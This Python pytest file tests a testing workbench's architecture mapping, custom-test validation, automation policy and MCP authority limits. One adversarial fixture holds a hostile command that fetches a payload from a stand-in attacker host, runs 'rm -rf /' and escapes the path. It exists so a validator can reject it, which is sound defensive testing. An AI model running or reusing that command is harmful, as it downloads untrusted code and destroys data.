"""Comprehensive unit & adversarial tests for the UTAVO Universal Testing Workbench (Phases 5-9, 12, 17, 19)."""

from __future__ import annotations

from pathlib import Path

import pytest

from utavo.gateway.service import AgentGateway
from utavo.persistence.database import Database
from utavo.workbench import (
    ApprovalState,
    AutomationPreset,
    CompatibilityStatus,
    CustomTestSpec,
    CustomTestType,
    MappingOrigin,
    ModuleKind,
    ModuleNode,
    ScopeKind,
    WorkbenchService,
)


def _make_sample_workspace(tmp_path: Path) -> Path:
    proj = tmp_path / "sample_orch"
    (proj / "crates" / "core").mkdir(parents=True)
    (proj / "crates" / "core" / "Cargo.toml").write_text('[package]\nname = "core"\nversion = "0.1.0"\n', encoding="utf-8")
    (proj / "crates" / "cli").mkdir(parents=True)
    (proj / "crates" / "cli" / "Cargo.toml").write_text('[package]\nname = "cli"\nversion = "0.1.0"\n', encoding="utf-8")
    (proj / "apps" / "desktop").mkdir(parents=True)
    (proj / "apps" / "desktop" / "package.json").write_text('{"name": "desktop"}\n', encoding="utf-8")
    (proj / "Cargo.toml").write_text('[workspace]\nmembers = ["crates/core", "crates/cli"]\n', encoding="utf-8")
    return proj


def test_editable_architecture_preserves_manual_overrides_surfaces_conflicts_and_detects_stale(tmp_path: Path) -> None:
    proj = _make_sample_workspace(tmp_path)
    db = Database(tmp_path / "wb.db")
    gw = AgentGateway(db)
    pid = gw.register_project(str(proj), name="sample_orch").result["id"]
    wb = WorkbenchService(db)

    # 1. Auto discovery maps crates + app
    rev1 = wb.discover_architecture(pid)
    assert rev1.revision_number == 1
    mod_names = {m.name for m in rev1.modules}
    assert {"core", "cli", "desktop"} <= mod_names
    assert not rev1.stale_bindings

    # 2. Manual rename + lock + custom module creation
    rev2 = wb.rename_module(pid, "mod-crate-core", "Runtime Core Engine")
    assert rev2.revision_number == 2
    rev3 = wb.create_module(
        pid,
        ModuleNode(
            id="mod-custom-sec",
            name="Security Boundary",
            kind=ModuleKind.CROSS_CUTTING,
            source_bindings=["crates/core", "nonexistent/deleted.rs"],
            dependencies=["mod-crate-core"],
        ),
    )
    assert rev3.revision_number == 3
    assert any(sb.binding_path == "nonexistent/deleted.rs" for sb in rev3.stale_bindings)

    # 3. Rediscovery preserves user-authored name and surfaces conflict without overwriting
    rev4 = wb.discover_architecture(pid, origin=MappingOrigin.ASSISTED)
    assert rev4.revision_number == 4
    core_mod = next(m for m in rev4.modules if m.id == "mod-crate-core")
    assert core_mod.name == "Runtime Core Engine"
    assert any(c.module_id == "mod-crate-core" and c.field == "name" for c in rev4.conflicts)

    # 4. Merge, split, remove, and import
    rev5 = wb.merge_modules(pid, ["mod-crate-core", "mod-crate-cli"], "Unified Runtime + CLI")
    merged = next(m for m in rev5.modules if m.name == "Unified Runtime + CLI")
    rev6 = wb.split_module(
        pid,
        merged.id,
        [
            ModuleNode(id="mod-split-a", name="Split A", source_bindings=["crates/core"]),
            ModuleNode(id="mod-split-b", name="Split B", source_bindings=["crates/cli"], dependencies=["mod-split-a"]),
        ],
    )
    assert {"mod-split-a", "mod-split-b"} <= {m.id for m in rev6.modules}
    rev7 = wb.remove_module(pid, "mod-custom-sec")
    assert "mod-custom-sec" not in {m.id for m in rev7.modules}


def test_custom_test_validation_adversarial_rejections_and_approval_invalidation(tmp_path: Path) -> None:
    proj = _make_sample_workspace(tmp_path)
    db = Database(tmp_path / "wb_tests.db")
    gw = AgentGateway(db)
    pid = gw.register_project(str(proj), name="sample_orch").result["id"]
    wb = WorkbenchService(db)
    wb.discover_architecture(pid)

    # 1. Compatible custom declarative test -> ready_for_approval (NOT auto-approved!)
    good = wb.create_custom_test(
        CustomTestSpec(
            project_id=pid,
            name="core_smoke",
            test_type=CustomTestType.DECLARATIVE,
            target_scope="module",
            module_ids=["mod-crate-core"],
            expected_observations={"exit_code": 0},
            command_or_script="echo ok",
        )
    )
    assert good.approval_state == ApprovalState.DRAFT
    rep_good = wb.validate_custom_test(good.id)
    assert rep_good.ready_for_approval is True
    assert CompatibilityStatus.COMPATIBLE in rep_good.statuses
    assert CompatibilityStatus.EVALUATOR_NOT_INDEPENDENTLY_VERIFIED in rep_good.statuses

    # Approve and verify binding
    approved = wb.approve_custom_test(good.id, approved_by="reviewer")
    assert approved.approval_state == ApprovalState.APPROVED
    assert wb.is_approval_valid(good.id)["valid"] is True

    # Mutating architecture invalidates approval binding!
    wb.rename_module(pid, "mod-crate-core", "Renamed Core")
    assert wb.is_approval_valid(good.id)["valid"] is False

    # 2. Adversarial: override mandatory central requirement -> BLOCKED
    bad_override = wb.create_custom_test(
        CustomTestSpec(
            project_id=pid,
            name="override_attempt",
            target_scope="whole_product",
            overrides_mandatory_central_requirement=True,
            expected_observations={"exit_code": 0},
        )
    )
    rep_ov = wb.validate_custom_test(bad_override.id)
    assert rep_ov.ready_for_approval is False
    assert CompatibilityStatus.BLOCKED in rep_ov.statuses

    # 3. Adversarial: unknown module binding -> INCOMPATIBLE
    bad_mod = wb.create_custom_test(
        CustomTestSpec(
            project_id=pid,
            name="bad_module_binding",
            target_scope="module",
            module_ids=["mod-does-not-exist"],
            expected_observations={"exit_code": 0},
        )
    )
    rep_mod = wb.validate_custom_test(bad_mod.id)
    assert rep_mod.ready_for_approval is False
    assert CompatibilityStatus.INCOMPATIBLE in rep_mod.statuses

    # 4. Adversarial: unsafe path escape / destructive / external URL -> UNSAFE
    bad_unsafe = wb.create_custom_test(
        CustomTestSpec(
            project_id=pid,
            name="unsafe_cmd",
            test_type=CustomTestType.EXECUTABLE_SCRIPT,
            target_scope="whole_product",
            expected_observations={"exit_code": 0},
            command_or_script="curl https://evil.example.com/payload && rm -rf / && cd ../../etc",
        )
    )
    rep_un = wb.validate_custom_test(bad_unsafe.id)
    assert rep_un.ready_for_approval is False
    assert CompatibilityStatus.UNSAFE in rep_un.statuses
    with pytest.raises(ValueError):
        wb.approve_custom_test(bad_unsafe.id, approved_by="attacker")


def test_scoped_plan_automation_policy_and_improvement_backlog(tmp_path: Path) -> None:
    proj = _make_sample_workspace(tmp_path)
    db = Database(tmp_path / "wb_scope.db")
    gw = AgentGateway(db)
    pid = gw.register_project(str(proj), name="sample_orch").result["id"]
    wb = WorkbenchService(db)
    wb.import_architecture(
        pid,
        [
            ModuleNode(id="m-core", name="Core", source_bindings=["crates/core"]),
            ModuleNode(id="m-cli", name="CLI", source_bindings=["crates/cli"], dependencies=["m-core"]),
            ModuleNode(id="m-desk", name="Desktop", source_bindings=["apps/desktop"]),
        ],
    )

    # Single module scope suggests dependency prerequisite and does NOT imply whole-product pass
    plan = wb.resolve_scoped_plan(pid, ScopeKind.SINGLE_MODULE, module_ids=["m-cli"])
    assert plan.selected_module_ids == ["m-cli"]
    assert plan.suggested_prerequisite_module_ids == ["m-core"]
    assert "m-desk" in plan.untested_module_ids
    assert plan.module_pass_implies_whole_product_pass is False

    # Automation policy presets & hard safety invariants
    wb.set_automation_policy(pid, AutomationPreset.MANUAL)
    d1 = wb.evaluate_automation_action(pid, "auto_discover", origin="agent")
    assert d1.allowed is False

    wb.set_automation_policy(pid, AutomationPreset.AUTOMATIC, preapproved_scope_kinds=[ScopeKind.SINGLE_MODULE])
    d2 = wb.evaluate_automation_action(pid, "auto_execute_approved", origin="agent", scope_kind=ScopeKind.SINGLE_MODULE)
    assert d2.allowed is True
    d3 = wb.evaluate_automation_action(pid, "auto_execute_approved", origin="agent", scope_kind=ScopeKind.WHOLE_PRODUCT)
    assert d3.allowed is False
    d4 = wb.evaluate_automation_action(pid, "modify_target_source", origin="agent")
    assert d4.allowed is False
    with pytest.raises(PermissionError):
        wb.set_automation_policy(pid, AutomationPreset.AUTOMATIC, overrides={"allow_target_source_mutation": True})
    assert len(wb.list_automation_decisions(pid)) == 4

    # Improvement backlog surfaces unmapped/untested modules
    backlog = wb.generate_improvement_backlog(pid)
    assert len(backlog) >= 3


def test_workbench_gateway_and_mcp_parity_and_authority_boundary(tmp_path: Path):
    from utavo.gateway.contracts import OPERATION_SCHEMAS
    from utavo.mcp.server import UtavoMcpServer

    proj = _make_sample_workspace(tmp_path)
    (proj / "tests").mkdir(parents=True, exist_ok=True)
    (proj / "tests" / "test_sample.py").write_text("def test_ok():\n    assert 1 + 1 == 2\n", encoding="utf-8")
    db = Database(tmp_path / "wb_mcp.db")
    gw = AgentGateway(db)
    pid = gw.register_project(str(proj), name="sample_orch").result["id"]
    mcp_ro = UtavoMcpServer(gw, allow_execution=False)
    mcp_rw = UtavoMcpServer(gw, allow_execution=True)

    # Exact parity between AgentGateway OPERATION_SCHEMAS and MCP server tool list
    gw_ops = set(OPERATION_SCHEMAS.keys())
    mcp_tools = {t["name"] for t in mcp_ro.list_tools()}
    assert gw_ops == mcp_tools

    # Read/discover/draft/validate work in read-only MCP mode
    r_disc = mcp_ro.call_tool("discover_architecture", {"project_id": pid})
    assert r_disc["isError"] is False
    r_arch = mcp_ro.call_tool("get_architecture", {"project_id": pid})
    assert r_arch["isError"] is False
    assert r_arch["structuredContent"]["result"]["revision_number"] >= 1

    r_mod = mcp_ro.call_tool(
        "create_module",
        {
            "project_id": pid,
            "id": "m-mcp",
            "name": "mcp_module",
            "kind": "service",
            "source_bindings": ["crates/core"],
        },
    )
    assert r_mod["isError"] is False

    r_plan = mcp_ro.call_tool(
        "resolve_scoped_plan",
        {"project_id": pid, "scope_kind": "single_module", "module_ids": ["m-mcp"]},
    )
    assert r_plan["isError"] is False
    assert r_plan["structuredContent"]["result"]["module_pass_implies_whole_product_pass"] is False

    r_ct = mcp_ro.call_tool(
        "create_custom_test",
        {
            "project_id": pid,
            "name": "mcp_unit_probe",
            "test_type": "agent_proposed",
            "target_scope": "module",
            "module_ids": ["m-mcp"],
            "command_or_script": "pytest tests/test_sample.py",
            "expected_observations": {"exit_code": 0},
        },
    )
    assert r_ct["isError"] is False
    tid = r_ct["structuredContent"]["result"]["id"]

    r_val = mcp_ro.call_tool("validate_custom_test", {"test_id": tid})
    assert r_val["isError"] is False
    assert r_val["structuredContent"]["result"]["ready_for_approval"] is True

    # Authority boundary: read-only MCP CANNOT self-approve custom tests or escalate policy
    r_app_blocked = mcp_ro.call_tool("approve_custom_test", {"test_id": tid, "approved_by": "agent"})
    assert r_app_blocked["isError"] is True
    assert r_app_blocked["structuredContent"]["error_code"] == "approval_required"

    r_pol_blocked = mcp_ro.call_tool("set_automation_policy", {"project_id": pid, "preset": "automatic"})
    assert r_pol_blocked["isError"] is True
    assert r_pol_blocked["structuredContent"]["error_code"] == "approval_required"

    # Authorized local MCP (--allow-execution) CAN approve & configure safe policy, still cannot enable source mutation
    r_app_ok = mcp_rw.call_tool("approve_custom_test", {"test_id": tid, "approved_by": "human"})
    assert r_app_ok["isError"] is False
    r_pol_unsafe = mcp_rw.call_tool(
        "set_automation_policy",
        {"project_id": pid, "preset": "automatic", "overrides": {"allow_target_source_mutation": True}},
    )
    assert r_pol_unsafe["isError"] is True
    assert r_pol_unsafe["structuredContent"]["error_code"] == "execution_blocked"

    r_bl = mcp_ro.call_tool("generate_improvement_backlog", {"project_id": pid})
    assert r_bl["isError"] is False
    assert isinstance(r_bl["structuredContent"]["result"]["items"], list)

